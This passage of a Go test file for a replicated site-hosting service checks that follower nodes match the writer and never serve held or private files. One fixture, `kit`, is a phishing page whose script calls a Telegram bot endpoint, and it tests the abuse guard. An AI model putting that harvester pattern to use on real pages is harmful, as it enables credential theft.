// wireFollower gives a follower its intake, which refuses forwards, and
// its mailer; a former writer's start removes the projects it ran then.
func (c *members) wireFollower(m *rigMember, n *testNode) {
	n.node.AttachForward()
	n.node.SetMailer(m.kit.mail.send)
	if n.node.FormerWriter() {
		c.projects.stop(m.name)
	}
}

// wireWriter gives a writer, whose API runs over st, what the provider
// gives it: a demotion that freezes st and stops the projects, the
// handover hooks (Pause and Unpause stop and start the projects; Freeze
// and Thaw turn st's follower mode on and off), and its mailer. Then the
// projects run, the start marker taken as the provider takes it.
func (c *members) wireWriter(m *rigMember, n *testNode, st *store.Store) error {
	n.node.SetOnDemote(func() {
		st.SetFollower(true)
		c.projects.stop(m.name)
	})
	n.hooks = &hookLog{st: st}
	h := n.hooks.hooks()
	pause, unpause := h.Pause, h.Unpause
	h.Pause = func(ctx context.Context) error {
		if err := pause(ctx); err != nil {
			return err
		}
		c.projects.stop(m.name)
		return nil
	}
	h.Unpause = func() {
		unpause()
		c.projects.start(m.name)
	}
	n.node.SetHandoverHooks(h)
	n.node.SetMailer(m.kit.mail.send)
	if n.node.StartContainersDue() {
		if err := n.node.StartContainersDone(); err != nil {
			return err
		}
	}
	c.projects.start(m.name)
	return nil
}

// serveOn switches the serving switch of every node on, as `sitebin
// cluster serve on` does on the writer, and waits until each is in
// rotation: PollOnce reads the writer's state file again, and makes a
// follower adopt the writer's state.
func serveOn(t *testing.T, w *testNode, nodes ...*testNode) {
	t.Helper()
	for _, n := range nodes {
		if err := cliServe(w.dir, io.Discard, []string{"on", n.node.Self().Name}); err != nil {
			t.Fatal(err)
		}
	}
	for _, n := range nodes {
		waitFor(t, time.Minute, n.node.Self().Name+" in rotation", func() bool {
			n.node.PollOnce(context.Background())
			return n.node.InRotation()
		})
	}
}

// waitFor polls cond for up to d.
func waitFor(t *testing.T, d time.Duration, what string, cond func() bool) {
	t.Helper()
	deadline := time.Now().Add(d)
	for !cond() {
		if time.Now().After(deadline) {
			t.Fatalf("timed out after %s waiting for %s", d, what)
		}
		time.Sleep(20 * time.Millisecond)
	}
}

// tail is the end of a log, for a failure message.
func tail(s string) string {
	const max = 6000
	if len(s) > max {
		return "..." + s[len(s)-max:]
	}
	return s
}

// --- comparing folders --------------------------------------------------------------

// replSnap records a data folder as replication compares it (featured's
// options: node-local and temporary paths left out, index links by the site
// they name). A structural folder (sites/, analytics/, cluster/, ...) is no
// unit's: its mode is the local writer's, and is left out. A folder below
// caddy/ keeps its mode: a follower makes it 0700, as Caddy does,
// and featured's writer folders are 0700 (unix only: Diff skips
// modes on Windows).
func replSnap(t *testing.T, dir string) storetest.Snapshot {
	t.Helper()
	s := storetest.Take(t, dir, featured.SnapshotOptions())
	for p, n := range s {
		if _, class, err := units.Of(p, n.Type == "dir"); err == nil && class == units.Structural && !strings.HasPrefix(p, "caddy/") {
			n.Mode = 0
			s[p] = n
		}
	}
	return s
}

func replDiff(t *testing.T, a, b string) []string {
	t.Helper()
	return storetest.Diff(replSnap(t, a), replSnap(t, b))
}

// replDiffAt is replDiff without the salts past their life at now
// (analytics.SaltPathExpired). The product leaves such a salt out of its
// unit's digest (units.SkipAt) and a follower never fetches one, so each
// node drops it by its own clock: a follower as it applies the salts, the
// writer at its next prune (its analytics housekeeping, once per UTC day).
// Until both did, one side holds it and the other does not, and both are
// right; once the writer pruned, the trees agree again, salts and all.
func replDiffAt(t *testing.T, a, b string, now time.Time) []string {
	t.Helper()
	sa, sb := replSnap(t, a), replSnap(t, b)
	for _, s := range []storetest.Snapshot{sa, sb} {
		for p := range s {
			if analytics.SaltPathExpired(p, now) {
				delete(s, p)
			}
		}
	}
	return storetest.Diff(sa, sb)
}

// latestClock is the latest of the nodes' clocks and the process's: a salt
// past its life by it may be gone on one node and kept on another.
func latestClock(nodes ...*testNode) time.Time {
	now := time.Now()
	for _, n := range nodes {
		if c := n.node.o.Now(); c.After(now) {
			now = c
		}
	}
	return now
}

// pendingUnit reports whether unit is pending on the follower f.
func pendingUnit(f *testNode, unit string) bool {
	return slices.ContainsFunc(f.node.Replica().Progress().Pending, func(u repl.PendingUnit) bool { return u.Unit == unit })
}

// waitSynced waits until the follower f has reconciled, has nothing pending,
// and holds what the writer holds, salts past their life at either node's
// clock aside (replDiffAt).
func waitSynced(t *testing.T, w, f *testNode, d time.Duration) {
	t.Helper()
	var last []string
	var p repl.Progress
	deadline := time.Now().Add(d)
	for {
		p = f.node.Replica().Progress()
		if p.Reconciled && len(p.Pending) == 0 {
			if last = replDiffAt(t, w.dir, f.dir, latestClock(w, f)); len(last) == 0 {
				return
			}
		}
		if time.Now().After(deadline) {
			t.Fatalf("%s never caught up with the writer in %s:\n%s\nprogress: %+v\nlog:\n%s",
				f.node.Self().Name, d, strings.Join(last, "\n"), p, tail(f.logs.String()))
		}
		time.Sleep(100 * time.Millisecond)
	}
}

// waitApplied makes every mark of the writer's journal durable and waits
// until the follower has applied everything up to the journal's head.
func waitApplied(t *testing.T, w, f *testNode) {
	t.Helper()
	j := w.node.Journal()
	if err := j.Flush(); err != nil {
		t.Fatal(err)
	}
	head, err := j.Head()
	if err != nil {
		t.Fatal(err)
	}
	waitFor(t, 2*time.Minute, fmt.Sprintf("the follower to apply up to %v", head), func() bool {
		p := f.node.Replica().Progress()
		return p.Applied.Seq >= head.Seq && len(p.Pending) == 0
	})
}

// --- asking a node ---------------------------------------------------------------

// authzReq is Caddy's forward_auth subrequest for a request on host for uri.
func authzReq(host, uri string, hdr map[string]string) *http.Request {
	req := httptest.NewRequest("GET", "/internal/authz", nil)
	req.Header.Set("X-Forwarded-Host", host)
	req.Header.Set("X-Forwarded-Uri", uri)
	req.Header.Set("X-Forwarded-Method", "GET")
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	return req
}

// answer is what authz said: its status, and every X-Sitebin-* header with
// the Location a redirect carries.
type answer struct {
	Status int
	Header map[string]string
}

func authzAt(n *testNode, req *http.Request) answer {
	rec := httptest.NewRecorder()
	n.internal.ServeHTTP(rec, req.Clone(context.Background()))
	a := answer{Status: rec.Code, Header: map[string]string{}}
	for k, v := range rec.Header() {
		if strings.HasPrefix(k, "X-Sitebin-") || k == "Location" {
			a.Header[k] = strings.Join(v, ", ")
		}
	}
	return a
}

// authzBoth sends the same Caddy-style authz request to the writer's API and
// to the follower's.
func authzBoth(t *testing.T, w, f *testNode, req *http.Request) (wa, fa answer) {
	t.Helper()
	return authzAt(w, req), authzAt(f, req)
}

// authzStatus is authz's status alone, for the probes.
func authzStatus(n *testNode, host, uri string) int {
	rec := httptest.NewRecorder()
	n.internal.ServeHTTP(rec, authzReq(host, uri, nil))
	return rec.Code
}

// publicAt sends a request to n's public handler.
func publicAt(n *testNode, method, host, target, body string, hdr map[string]string) *httptest.ResponseRecorder {
	req := httptest.NewRequest(method, target, strings.NewReader(body))
	req.Host = host
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	rec := httptest.NewRecorder()
	n.public.ServeHTTP(rec, req)
	return rec
}

// isGate503 fails the test unless the answer is the serving gate's refusal.
func isGate503(t *testing.T, what string, code int, h http.Header) {
	t.Helper()
	if code != http.StatusServiceUnavailable || h.Get("Retry-After") != "30" {
		t.Errorf("%s = %d (Retry-After %q), want the serving gate's 503", what, code, h.Get("Retry-After"))
	}
}

// --- the probe ------------------------------------------------------------------

// probe samples a follower over and over while a change replicates to it.
// It counts its conclusive samples (sample.conclusive), those taken while
// the probed unit was pending on the follower, and those the follower
// served (authz 200): a probe that never saw the apply window, or never saw
// the site served, proves nothing. Every sample, conclusive
// or not, is checked for a violation.
type probe struct {
	stop, done                  chan struct{}
	conclusive, pending, served atomic.Int64
	mu                          sync.Mutex
	bad                         string
}

// sample is one look at the follower: the authz status it saw, why it broke
// the rule ("" when it did not), and whether it is conclusive: every read of
// the follower's file it made, and the authz answer, completed. A file that
// is not there is a completed read; any other read error is not.
type sample struct {
	status     int
	bad        string
	conclusive bool
}

// startProbe runs look in a loop on the follower f until end.
func startProbe(f *testNode, unit string, look func() sample) *probe {
	p := &probe{stop: make(chan struct{}), done: make(chan struct{})}
	go func() {
		defer close(p.done)
		for {
			select {
			case <-p.stop:
				return
			default:
			}
			pending := pendingUnit(f, unit)
			s := look()
			if s.bad != "" {
				p.mu.Lock()
				if p.bad == "" {
					p.bad = s.bad
				}
				p.mu.Unlock()
			}
			if s.conclusive {
				p.conclusive.Add(1)
				if pending {
					p.pending.Add(1)
				}
				if s.status == http.StatusOK {
					p.served.Add(1)
				}
			}
			// A short pause between samples: on Windows a file a sample
			// holds open cannot be renamed over, and an apply that meets
			// one is retried with its backoff.
			time.Sleep(probePause)
		}
	}()
	return p
}

// probePause is the pause between two samples.
const probePause = 500 * time.Microsecond

// minSamples is the fewest conclusive samples a probe takes in a round.
const minSamples = 20

// roundRepeats is how often a round short of minSamples is repeated before
// the test fails: a loaded host can starve one short round of samples.
const roundRepeats = 3

// end stops the probe. A sample that broke the rule fails the test first,
// in every round, repeated or not. A round with fewer than minSamples
// conclusive samples showed too little: ok is false, and the caller repeats
// it, unless last says it was the last try, which fails the test. A round
// with enough samples but none while the unit was pending, or none the
// follower served, fails the test.
func (p *probe) end(t *testing.T, round string, last bool) (samples, pending int64, ok bool) {
	t.Helper()
	close(p.stop)
	<-p.done
	if p.bad != "" {
		t.Fatalf("%s: %s", round, p.bad)
	}
	samples, pending = p.conclusive.Load(), p.pending.Load()
	switch {
	case samples < minSamples && last:
		t.Fatalf("%s: %d conclusive samples, want at least %d (the round was tried %d times)", round, samples, minSamples, roundRepeats+1)
	case samples < minSamples:
		t.Logf("%s: %d conclusive samples, fewer than %d; the round is repeated", round, samples, minSamples)
		return samples, pending, false
	case pending < 1:
		t.Fatalf("%s: no conclusive sample was taken while the unit was pending (%d samples)", round, samples)
	case p.served.Load() < 1:
		t.Fatalf("%s: the follower served none of the %d samples", round, samples)
	}
	return samples, pending, true
}

// holds reports whether the file at p holds exactly want.
func holds(p string, want []byte) bool {
	b, err := os.ReadFile(p)
	return err == nil && bytes.Equal(b, want)
}

// readHolds is holds for a probe: whether the file at p holds exactly want,
// and whether the read completed (a file that is not there is a completed
// read, any other error is not).
func readHolds(p string, want []byte) (held, read bool) {
	b, err := os.ReadFile(p)
	if err != nil {
		return false, errors.Is(err, os.ErrNotExist)
	}
	return bytes.Equal(b, want), true
}

// probeRounds runs rounds rounds of round, each repeated while it is short
// of conclusive samples (probe.end), and returns the samples of the rounds
// that counted.
func probeRounds(t *testing.T, rounds int, round func(name string) *probe) (samples, pending int64) {
	t.Helper()
	for i := range rounds {
		for try := 0; ; try++ {
			name := fmt.Sprintf("round %d", i+1)
			if try > 0 {
				name += fmt.Sprintf(" (repeat %d)", try)
			}
			n, pn, ok := round(name).end(t, name, try == roundRepeats)
			if ok {
				samples, pending = samples+n, pending+pn
				break
			}
		}
	}
	return samples, pending
}

// fileMeta reads the meta of site id in dir; ok is false without one that
// parses.
func fileMeta(dir, id string) (store.Meta, bool) {
	b, err := os.ReadFile(filepath.Join(dir, "sites", id, "meta.json"))
	if err != nil {
		return store.Meta{}, false
	}
	m, err := store.DecodeMeta(b)
	return m, err == nil
}

// slowChunks makes every chunk of the writer's file and delta streams take
// 20 ms while slow is set, so the window in which a follower applies a site
// is wide.
func slowChunks(slow *atomic.Bool) func(*rig) {
	return func(r *rig) {
		r.writer = func(o *repl.WriterOptions) {
			o.OnChunk = func(string, string, int64) {
				if slow.Load() {
					time.Sleep(20 * time.Millisecond)
				}
			}
		}
	}
}

// --- the tests --------------------------------------------------------------------

// noiseBytes is n reproducible random bytes.
func noiseBytes(seed byte, n int) []byte {
	var s [32]byte
	s[0] = seed
	b := make([]byte, n)
	rand.NewChaCha8(s).Read(b)
	return b
}

type change struct {
	name string
	do   func() error
}

// scriptedChanges are 30 changes through the writer's stores, each one the
// stores mark in the journal: files, metas, domains, redirects, locks,
// trust, forms, a deletion, reports, zones, accounts, ownership and salts.
func scriptedChanges(w *testNode, root *featured.Root) []change {
	st, acc, own := root.Store, root.Accounts, root.Owner
	sites := root.Sites
	salts := analytics.NewSalts(root.Dir)
	salts.OnChange(func() { w.node.Journal().Mark(store.UnitSalts, true) })
	var n1 *store.Site
	var carol *account.Account
	update := func(s *store.Site, fn func(*store.Meta)) error {
		return st.Update(s, func(m *store.Meta) error { fn(m); return nil })
	}
	page := func(s string) io.Reader { return strings.NewReader(s) }
	big := noiseBytes(9, 2<<20)
	copy(big[1<<20:], "a change in the middle of a large page")
	return []change{
		{"create a site", func() (err error) { n1, _, err = st.Create(); return err }},
		{"upload its page", func() error { return st.SaveFile(n1, "index.html", page("<!doctype html><title>new</title>")) }},
		{"upload a nested file", func() error { return st.SaveFile(n1, "a/b/c.txt", page("deep")) }},
		{"change a large page (a delta)", func() error { return st.SaveFile(sites["plain"], "index.html", bytes.NewReader(big)) }},
		{"overwrite a nested file", func() error { return st.SaveFile(sites["plain"], "a/b/c.txt", page("changed")) }},
		{"delete a file", func() error { return st.DeleteFile(sites["plain"], "notes.tmp") }},
		{"rename a site", func() error { return update(sites["spa"], func(m *store.Meta) { m.Name = "renamed" }) }},
		{"attach a domain", func() error { return st.AddDomain(n1, "new.example.test") }},
		{"attach a path domain", func() error { return st.AddDomain(n1, "new.example.test/docs") }},
		{"attach a www domain", func() error { return st.AddDomain(n1, "www.new.example.test") }},
		{"redirect a domain", func() error { return st.SetDomainRedirect(n1, "www.new.example.test", "new.example.test", 302) }},
		{"switch a generated address off", func() error { return st.SetViewAddress(n1, store.ViewOff, "", 0) }},
		{"detach a domain", func() error { return st.RemoveDomain(sites["domains"], "api.tmp1.example") }},
		{"change a view password", func() error {
			return update(sites["private"], func(m *store.Meta) { m.ViewPasswordHash = auth.HashPassword("another-secret") })
		}},
		{"protect a site", func() error {
			return update(sites["spa"], func(m *store.Meta) {
				m.ViewPasswordProtected, m.ViewPasswordHash = true, auth.HashPassword("spa-secret")
			})
		}},
		{"set an expiry", func() error {
			return update(sites["trusted"], func(m *store.Meta) { at := time.Now().Add(240 * time.Hour).UTC(); m.ExpiresAt = &at })
		}},
		{"lock a site", func() error {
			_, err := st.SetLock(sites["viewer"], &store.SiteLock{At: time.Now().UTC(), By: store.LockByAdmin, Reason: "a case"})
			return err
		}},
		{"unlock a site", func() error { _, err := st.SetLock(sites["locked"], nil); return err }},
		{"trust a site", func() error { return st.SetTrusted(n1, true) }},
		{"add a form", func() error {
			_, err := st.AddForm(sites["trusted"], store.Form{Name: "second", Recipient: "owner@example.test"}, 3)
			return err
		}},
		{"make a site an SPA", func() error { return st.WriteSPAMarker(n1) }},
		{"record provenance", func() error {
			return st.RecordProvenance(n1, provenance.Entry{Time: time.Now().UTC(), Action: "upload", Surface: "api"})
		}},
		{"delete a site", func() error { return st.Delete(sites["expired"]) }},
		{"file a report", func() error {
			return st.AddReport(store.Report{Time: time.Now().UTC(), Target: "https://y.example/", Reason: "phishing", Via: store.ReportViaPage})
		}},
		{"claim a zone", func() error {
			if _, err := st.ClaimZone(context.Background(), n1Owner(acc), "later.example"); !errors.Is(err, store.ErrZonePending) {
				return fmt.Errorf("claim of an unproven zone: %v", err)
			}
			return nil
		}},
		{"sign up an account", func() (err error) {
			carol, err = acc.CreateLocal("carol@example.test", "hash-not-real", "free")
			return err
		}},
		{"link a site to it", func() error { return acc.LinkSite(carol, n1.ViewID) }},
		{"tag a site", func() error {
			return acc.UpdateTags(carol.ID, func(r *account.TagRegistry) error {
				r.Sites = map[string][]string{n1.ViewID: {"green"}}
				return nil
			})
		}},
		{"share a site", func() error { return own.LinkShare(carol.ID, sites["trusted"].ViewID) }},
		{"make a salt", func() error {
			_, err := salts.For(time.Now().UTC().AddDate(0, 0, 1).Format("2006-01-02"))
			return err
		}},
	}
}

// n1Owner is an account to claim a zone with: the first one listed.
func n1Owner(acc *account.Store) string {
	ids, err := acc.ListIDs()
	if err != nil || len(ids) == 0 {
		return ""
	}
	return ids[0]
}

// With reconciliation off, the journal alone carries 30 scripted changes:
// after them the follower holds exactly what the writer holds, and no
// reconciliation ran since the start's.
func TestFollowerEqualsWriterAfterJournal(t *testing.T) {
	t.Parallel()
	w, fs, root := bootCluster(t, 1, func(r *rig) {
		r.follower = func(o *repl.FollowerOptions) { o.Reconcile = 24 * time.Hour }
	})
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	start := f.node.Replica().Progress().LastReconcile
	if start.IsZero() {
		t.Fatal("the start reconciliation never finished")
	}

	changes := scriptedChanges(w, root)
	if len(changes) != 30 {
		t.Fatalf("%d scripted changes, want 30", len(changes))
	}
	for _, c := range changes {
		if err := c.do(); err != nil {
			t.Fatalf("%s: %v", c.name, err)
		}
	}
	waitApplied(t, w, f)
	if d := replDiff(t, w.dir, f.dir); len(d) > 0 {
		t.Fatalf("after the journal, the follower differs from the writer:\n%s\nlog:\n%s", strings.Join(d, "\n"), tail(f.logs.String()))
	}
	if p := f.node.Replica().Progress(); !p.LastReconcile.Equal(start) {
		t.Fatalf("a reconciliation ran at %v (the start's at %v): the journal did not carry the changes alone", p.LastReconcile, start)
	}
}

// A fresh joiner of a built writer holds exactly what the writer holds once
// its first reconciliation is done.
func TestFollowerEqualsWriterAfterReconcileFromEmpty(t *testing.T) {
	t.Parallel()
	w, fs, _ := bootCluster(t, 1)
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	if p := f.node.Replica().Progress(); !p.Reconciled || !p.ReconcileClean {
		t.Fatalf("after the first reconciliation: %+v", p)
	}
}

// The writer deletes Caddy keys and the folders they leave empty, as Caddy's
// file_system does; a follower applies each key unit's deletion and
// removes the emptied folders below caddy/ too, never caddy/ itself,
// so the two stay tree-equal.
func TestFollowerRemovesEmptiedCaddyFolders(t *testing.T) {
	t.Parallel()
	w, fs, _ := bootCluster(t, 1)
	f := fs[0]
	waitSynced(t, w, f, 2*time.Minute)
	const issuer = "certificates/acme-v02.api.letsencrypt.org-directory"
	gone := []string{
		"ocsp/example.test-abc123",                                         // ocsp/ empties
		"pki/authorities/local/root.crt", "pki/authorities/local/root.key", // pki/ empties, three levels
		issuer + "/wildcard_.example.test/wildcard_.example.test.key", // its folder empties, the issuer's does not
	}
	for _, key := range gone {
		p := filepath.Join(w.dir, "caddy", filepath.FromSlash(key))
		if err := os.Remove(p); err != nil {
			t.Fatal(err)
		}
		// Remove what the delete left empty, up to caddy/ itself, as
		// FileStorage does.
		for d := filepath.Dir(p); d != filepath.Join(w.dir, "caddy"); d = filepath.Dir(d) {
			if err := os.Remove(d); err != nil {
				break // not empty
			}
		}
		w.node.Journal().Mark(units.CaddyName(key), true)
	}
	waitApplied(t, w, f)
	if d := replDiff(t, w.dir, f.dir); len(d) > 0 {
		t.Fatalf("after the deletions, the follower differs from the writer:\n%s\nlog:\n%s", strings.Join(d, "\n"), tail(f.logs.String()))
	}
	for _, rel := range []string{"caddy/ocsp", "caddy/pki", "caddy/" + issuer + "/wildcard_.example.test"} {
		if _, err := os.Lstat(filepath.Join(f.dir, filepath.FromSlash(rel))); !errors.Is(err, os.ErrNotExist) {
			t.Errorf("the follower still holds %s: %v", rel, err)
		}
	}
	for _, rel := range []string{"caddy", "caddy/" + issuer + "/example.test/example.test.crt"} {
		if _, err := os.Lstat(filepath.Join(f.dir, filepath.FromSlash(rel))); err != nil {
			t.Errorf("the follower lost %s: %v", rel, err)
		}
	}
}

// One writer, two followers catching up at once, and a writer that serves
// only two streams at a time, one per follower: both
// converge, and a stream over the cap is answered BUSY and asked again,
// never counted as a failed apply.
func TestThreeNodesConverge(t *testing.T) {
	t.Parallel()
	w, fs, _ := bootCluster(t, 2, func(r *rig) {
		r.writer = func(o *repl.WriterOptions) {
			o.MaxStreams = 2
			// Each chunk takes a little while, so streams overlap.
			o.OnChunk = func(string, string, int64) { time.Sleep(2 * time.Millisecond) }
		}
	})
	for _, f := range fs {
		waitSynced(t, w, f, 3*time.Minute)
	}
	asked := 0
	for _, f := range fs {
		for _, line := range strings.Split(f.logs.String(), "\n") {
			busy := strings.Contains(line, repl.CodeBusy) || strings.Contains(line, "too many replication requests")
			switch {
			case !busy:
			case strings.Contains(line, "level=WARN"), strings.Contains(line, "level=ERROR"):
				t.Errorf("%s logged a failure for a BUSY answer: %s", f.node.Self().Name, line)
			default:
				asked++
			}
		}
	}
	if asked == 0 {
		t.Error("no follower was ever answered BUSY: the test did not load the writer's streams")
	}
}

// kit is a copy of internal/store/guard_test.go's kit: enough of a
// credential harvester for the abuse guard to hold it.
const kit = `<html><head><title>Account Verification</title></head><body>
<input type="password" id="password">
<script>fetch("https://api.telegram.org/bot8874059130:AAG/sendMessage")</script></body></html>`

// A held file is never served by a follower: on 20 fresh untrusted sites the
// writer's guard holds a phishing kit (a scanner lock, the file kept as
// evidence), and a probe asks the follower's authz all the while. A 200 for
// /index.html never coincides with the follower's index.html holding the kit.
func TestFollowerNeverServesAHeldFile(t *testing.T) {
	t.Parallel()
	var slow atomic.Bool
	w, fs, root := bootCluster(t, 1, slowChunks(&slow))
	f := fs[0]
	st := root.Store
	waitSynced(t, w, f, 2*time.Minute)
	serveOn(t, w, w, f)
	slow.Store(true)
	want := []byte(kit)
	samples, pending := probeRounds(t, 20, func(round string) *probe {
		s, _, err := st.Create()
		if err != nil {
			t.Fatal(err)
		}
		host, unit := s.ViewID+"."+rigView, store.SiteUnit(s.ViewID)
		page := filepath.Join(f.dir, "sites", s.ViewID, "files", "index.html")
		waitFor(t, time.Minute, round+": the follower serving the new site", func() bool {
			return authzStatus(f, host, "/index.html") == http.StatusOK
		})
		p := startProbe(f, unit, func() sample {
			before, read := readHolds(page, want)
			sm := sample{status: authzStatus(f, host, "/index.html")}
			sm.conclusive = read && sm.status != 0
			if before && sm.status == http.StatusOK {
				after, read := readHolds(page, want)
				sm.conclusive = sm.conclusive && read
				if after {
					sm.bad = "the follower's authz admitted /index.html while its index.html held the kit"
				}
			}
			return sm
		})
		if err := st.SaveFile(s, "index.html", strings.NewReader(kit)); !errors.Is(err, store.ErrHeld) {
			t.Fatalf("%s: SaveFile of the kit = %v, want it held", round, err)
		}
		if m, ok := fileMeta(w.dir, s.ViewID); !ok || m.Locked == nil || m.Locked.By != store.LockByScanner {
			t.Fatalf("%s: the writer's guard did not lock the site", round)
		}
		waitFor(t, time.Minute, round+": the scanner lock and the kit on the follower", func() bool {
			m, ok := fileMeta(f.dir, s.ViewID)
			return ok && m.Locked != nil && m.Locked.By == store.LockByScanner && holds(page, want) && !pendingUnit(f, unit)
		})
		return p
	})
	t.Logf("20 rounds, %d conclusive samples, %d while the site was pending", samples, pending)
}

// A private file is never served without the password by a follower: 20
// rounds of the password switched on with a private upload, then switched
// off with the private file deleted, while a probe asks the follower's
// authz without a view cookie. A 200 never coincides with the private bytes
// on the follower.
func TestFollowerNeverServesPrivateFilesWithoutPassword(t *testing.T) {
	t.Parallel()
	var slow atomic.Bool
	w, fs, root := bootCluster(t, 1, slowChunks(&slow))
	f := fs[0]
	st := root.Store
	s, _, err := st.Create()
	if err != nil {
		t.Fatal(err)
	}
	if err := st.SaveFile(s, "index.html", strings.NewReader("<!doctype html><title>public</title>")); err != nil {
		t.Fatal(err)
	}
	waitSynced(t, w, f, 2*time.Minute)
	serveOn(t, w, w, f)
	slow.Store(true)
	host, unit := s.ViewID+"."+rigView, store.SiteUnit(s.ViewID)
	private := filepath.Join(f.dir, "sites", s.ViewID, "files", "private.html")
	hash := auth.HashPassword("round-secret")
	set := func(fn func(*store.Meta)) {
		t.Helper()
		if err := st.Update(s, func(m *store.Meta) error { fn(m); return nil }); err != nil {
			t.Fatal(err)
		}
	}
	samples, pending := probeRounds(t, 20, func(round string) *probe {
		secret := []byte(fmt.Sprintf("<!doctype html><title>private, %s</title>", round))
		p := startProbe(f, unit, func() sample {
			before, read := readHolds(private, secret)
			sm := sample{status: authzStatus(f, host, "/private.html")}
			sm.conclusive = read && sm.status != 0
			if before && sm.status == http.StatusOK {
				after, read := readHolds(private, secret)
				sm.conclusive = sm.conclusive && read
				if after {
					sm.bad = "the follower's authz admitted /private.html without a view cookie while it held the private bytes"
				}
			}
			return sm
		})
		// The password on, then the private upload.
		set(func(m *store.Meta) { m.ViewPasswordProtected, m.ViewPasswordHash = true, hash })
		if err := st.SaveFile(s, "private.html", bytes.NewReader(secret)); err != nil {
			t.Fatal(err)
		}
		waitFor(t, time.Minute, round+": the password and the private file on the follower", func() bool {
			m, ok := fileMeta(f.dir, s.ViewID)
			return ok && m.ViewPasswordProtected && holds(private, secret) && !pendingUnit(f, unit)
		})
		// The private file deleted, then the password off.
		if err := st.DeleteFile(s, "private.html"); err != nil {
			t.Fatal(err)
		}
		set(func(m *store.Meta) { m.ViewPasswordProtected, m.ViewPasswordHash = false, "" })
		waitFor(t, time.Minute, round+": the follower open again without the private file", func() bool {
			m, ok := fileMeta(f.dir, s.ViewID)
			_, err := os.Lstat(private)
			return ok && !m.ViewPasswordProtected && errors.Is(err, os.ErrNotExist) && !pendingUnit(f, unit)
		})
		return p
	})
	t.Logf("20 rounds, %d conclusive samples, %d while the site was pending", samples, pending)
}

// A follower in rotation serves every content address from its read-only
// copy exactly as the writer does, answers the view apex itself, forwards
// what is the writer's (a container, a path view, the unlock, a create),
// and writes nothing while it serves.
func TestEveryContentRouteServesFromAReadOnlyFollower(t *testing.T) {
	t.Parallel()
	w, fs, root := bootCluster(t, 1)
	f := fs[0]
	// The container's app runs on the writer: its address names an upstream
	// there.
	c := root.Sites["container"]
	if err := root.Store.Update(c, func(m *store.Meta) error {
		m.Container.Services = []store.ContainerService{
			{Name: "web", Host: "sb-" + c.ViewID + "-web.sb-" + c.ViewID, Ports: []int{8080}},
			{Name: "admin", Host: "sb-" + c.ViewID + "-admin.sb-" + c.ViewID, Ports: []int{9090}},
		}
		return nil
	}); err != nil {
		t.Fatal(err)
	}
	waitSynced(t, w, f, 2*time.Minute)

	// 1. In rotation, and what the follower holds now.
	serveOn(t, w, w, f)
	before := storetest.Take(t, f.dir, featured.SnapshotOptions())

	// 2. Every featured address: the same status and X-Sitebin-* headers.
	site := func(role string) string { return root.Sites[role].ViewID + "." + rigView }
	for _, r := range []struct {
		name, host, uri string
		want            int
	}{
		{"a subdomain view", site("plain"), "/", 200},
		{"a nested file", site("plain"), "/a/b/c.txt", 200},
		{"a missing file's not-found name", site("plain"), "/missing.html", 200},
		{"a custom domain", "example.test", "/", 200},
		{"a path domain", "example.test", "/docs/", 200},
		{"a path domain without its slash", "example.test", "/docs", 308},
		{"a path domain named like a temp file", "tmp-paths.example", "/v.tmp-2/", 200},
		{"a redirect", "www.example.test", "/page?x=1", 301},
		{"a view address switched off", site("domains"), "/", 404},
		{"a locked site", site("locked"), "/", 410},
		{"an expired site", site("expired"), "/", 410},
		{"a password gate", site("private"), "/", 401},
		{"the viewer", site("viewer"), "/", 200},
		{"an SPA route", site("spa"), "/some/route", 200},
		{"a trusted site", site("trusted"), "/", 200},
		{"a site with a repository", site("git"), "/", 200},
		{"no site", "abcdefghijklmnopqrstuvwxyz." + rigView, "/", 404},
		{"the view apex", rigView, "/", 404},
	} {
		wa, fa := authzBoth(t, w, f, authzReq(r.host, r.uri, nil))
		if wa.Status != r.want {
			t.Errorf("%s: the writer answers %+v, want %d", r.name, wa, r.want)
		}
		if !reflect.DeepEqual(wa, fa) {
			t.Errorf("%s: the writer answers %+v, the follower %+v", r.name, wa, fa)
		}
	}
	// A container: the writer names its app; the follower runs none, and
	// with forwarding live (the rig enables it, as serve() does)
	// names its forward listener, with the site's folder for the
	// security headers.
	wa, fa := authzBoth(t, w, f, authzReq(site("container"), "/", nil))
	if wa.Status != 200 || wa.Header["X-Sitebin-Upstream"] != "sb-"+c.ViewID+"-web.sb-"+c.ViewID+":8080" {
		t.Errorf("a container on the writer: %+v", wa)
	}
	if fa.Status != 200 || fa.Header["X-Sitebin-Upstream"] != httpapi.ForwardBackend || fa.Header["X-Sitebin-Site"] != c.ViewID {
		t.Errorf("a container on the follower: %+v, want 200 with upstream %s and the site", fa, httpapi.ForwardBackend)
	}
	// Path views are the base domain's, and so the writer's (now
	// forwarded): on an instance that serves them (one domain), the writer
	// answers as usual; the follower looks nothing up and names its forward
	// listener. The site's own address there stays equal.
	pathOver := map[string]string{"SITEBIN_VIEW_DOMAIN": "", "SITEBIN_VIEW_ACCESS": "both"}
	wp, fp := &testNode{dir: w.dir, node: w.node}, &testNode{dir: f.dir, node: f.node}
	setAPI(t, wp, root.Store, pathOver)
	fst, err := store.NewFollower(f.dir, rigBase, 64<<20, 1000)
	if err != nil {
		t.Fatal(err)
	}
	setAPI(t, fp, fst, pathOver)
	for _, r := range []struct {
		role string
		want int
	}{{"plain", 200}, {"private", 401}} {
		id := root.Sites[r.role].ViewID
		pv := authzReq(rigBase, "/v/"+id+"/", map[string]string{"X-Sitebin-View": id})
		wa, fa := authzBoth(t, wp, fp, pv)
		if wa.Status != r.want {
			t.Errorf("the %s path view on the writer: %+v, want %d", r.role, wa, r.want)
		}
		if want := (answer{Status: 200, Header: map[string]string{"X-Sitebin-Upstream": httpapi.ForwardBackend}}); !reflect.DeepEqual(fa, want) {
			t.Errorf("the %s path view on the follower: %+v, want %+v", r.role, fa, want)
		}
		wa, fa = authzBoth(t, wp, fp, authzReq(id+"."+rigBase, "/", nil))
		if wa.Status != r.want || !reflect.DeepEqual(wa, fa) {
			t.Errorf("the %s site's own address on one domain: the writer %+v, the follower %+v", r.role, wa, fa)
		}
	}

	// 3. The view-password unlock is the writer's:
	// the writer's cookie opens the site there and (one replicated secret)
	// on the follower too, and the follower forwards its own unlock, whose
	// cookie, the writer's, admits on both.
	form := map[string]string{"Content-Type": "application/x-www-form-urlencoded", "X-Forwarded-For": "198.51.100.7"}
	for _, u := range []struct {
		name string
		n    *testNode
